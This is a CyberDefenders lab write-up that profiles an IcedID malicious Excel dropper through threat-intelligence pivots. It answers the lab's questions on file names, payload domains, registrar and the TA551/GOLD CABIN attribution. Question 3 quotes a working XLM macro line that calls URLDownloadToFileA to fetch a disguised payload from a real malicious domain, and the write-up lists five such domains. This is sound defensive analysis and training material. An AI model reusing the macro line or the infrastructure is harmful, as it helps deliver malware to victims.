# IcedID Lab – CyberDefenders

## Introduction

**Category:** Threat Intelligence

This lab involved profiling an IcedID sample using only its file hash. The scenario describes a threat group running widespread phishing campaigns in which IcedID was the most frequently delivered payload. No sample or capture was provided, so the investigation relied entirely on open threat intelligence sources: VirusTotal for file metadata and network relationships, Tria.ge for the extracted malware configuration, and MITRE ATT&CK for attribution.

The hash provided with the lab was:

```text
191eda0c539d284b29efe556abb05cd75a9077a0
```

IcedID (also known as BokBot) began as a banking trojan and has since been used primarily as a loader, establishing initial access and fetching follow-on payloads. The sample analysed here is an early stage in that chain: a malicious Excel document that downloads the next stage.

## Question 1 – Identifying the File Name

I searched the hash on VirusTotal and reviewed the **Names** section of the **Details** tab, which lists every file name the sample has been submitted under.

![icedidname](icedidname.png)

Several names were recorded, including hash-based names and generic labels such as `sample_04.xlsx`. The name that reflected how the file was distributed to victims was:

```text
document-1982481273.xlsm
```

The `.xlsm` extension denotes a macro-enabled Excel workbook. Generic, numbered document names of this kind are typical of mass phishing attachments, as they appear routine while carrying executable macro content.

## Question 2 – Identifying the Deployed File

Next, I reviewed the **Relations** tab to see which URLs the document contacted when it was opened in sandbox environments.

![gif](gif.png)

The **Contacted URLs** section showed requests to several different domains, all for the same resource under the `/ds/` path. The deployed file was:

```text
3003.gif
```

Despite the `.gif` extension, this file is the next-stage payload rather than an image. Disguising a payload with a harmless file extension helps the download blend in with ordinary web traffic and can evade basic content filtering.

## Question 3 – Counting the Payload Domains

![executioncall](executioncall.png)

To confirm exactly where the payload was fetched from, I reviewed the sample's report on Tria.ge, which extracted the document's malicious configuration. The **Malware Config** section showed the XLM 4.0 macro source, with one download instruction per line:

```text
=CALL("URLMon", "URLDownloadToFileA", "JCCB", 0, "https://metaflip.io/ds/3003.gif", "..\ksjvoefv.skd")
```

Each line attempted to download `3003.gif` from a different domain and save it locally under a randomised name:

- `metaflip.io`
- `partsapp.com.br`
- `columbia.aula-web.net`
- `tajushariya.com`
- `agenbolatermurah.com`

The number of domains used to download the payload was:

```text
5
```

Supplying several fallback domains makes the dropper resilient. If one host is taken down or blocked, the macro simply proceeds to the next, so blocking a single indicator is not enough to prevent infection.

## Question 4 – Identifying the Predominant DNS Registrar

![namecheap](namecheap.png)

Returning to VirusTotal, the **Contacted Domains** section lists each domain alongside its registrar. Among the malicious domains for which a registrar was recorded, the one highlighted for the payload infrastructure was:

```text
NameCheap
```

Registrar information is a useful pivot in threat intelligence. Threat actors often reuse the same registrars and registration patterns across campaigns, which can help analysts link new infrastructure to known activity.

## Question 5 – Identifying the Threat Actor

With the infrastructure mapped, the final step was attribution. Searching for the groups known to distribute IcedID through malicious Office documents led to the MITRE ATT&CK entry for TA551.

![goldcabin](goldcabin.png)

TA551 (G0127) is a financially motivated group, active since at least 2018, that distributes malware through email campaigns targeting English, German, Italian and Japanese speakers. ATT&CK lists the following associated group names: **GOLD CABIN** and **Shathak**.

The threat actor linked to the sample was:

```text
GOLD CABIN
```

Different vendors track the same actor under different names. GOLD CABIN is Secureworks' designation for the group that MITRE tracks as TA551, so checking the associated group names is necessary when an answer is expected in a particular vendor's naming convention.

## Question 6 – Identifying the Download Function

The final question concerned the function used during the execution phase to retrieve additional payloads. The Tria.ge configuration shown in Question 3 answers this directly, as every line of the macro calls the same Windows API through `URLMon`:

```text
URLDownloadToFileA
```

`URLDownloadToFileA` is a function in `urlmon.dll` that downloads a resource from a URL and writes it straight to disk in a single call. Because Excel 4.0 (XLM) macros can invoke Windows API functions directly through `CALL`, the document did not need to drop a separate downloader; the spreadsheet itself retrieved the next stage.

## Conclusion

This lab demonstrated how much can be established about a threat from a single hash. By pivoting between VirusTotal, Tria.ge and MITRE ATT&CK, I was able to recover the lure document's name, the disguised payload, the full set of download domains, the registrar used for the infrastructure, the responsible threat actor, and the exact API used to fetch the next stage.

The investigation also showed how the sources complement each other. VirusTotal provided the breadth of relationships, Tria.ge provided the decoded macro that explained *how* those relationships arose, and ATT&CK placed the activity in the context of a known group.

Key skills developed in this lab:

- Pivoting from a file hash to file names, URLs and domains on VirusTotal
- Reading extracted malware configuration and XLM macro code on Tria.ge
- Recognising disguised payloads and redundant download infrastructure
- Using registrar data as an infrastructure pivot
- Attributing activity to a threat actor and reconciling vendor naming conventions
